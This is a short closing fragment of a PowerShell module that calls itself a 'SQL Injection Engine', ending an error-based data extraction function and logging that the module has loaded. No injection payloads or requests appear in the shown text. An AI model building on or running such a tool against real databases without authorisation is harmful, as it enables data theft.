        } catch {}
    }
    Write-Log 'Error-based data extraction complete' 'Green' '*'
    return $results
}

$global:SOSQLLoaded = $true
Write-Log 'SQL Injection Engine module loaded (v5.1)' -Color 'Green'
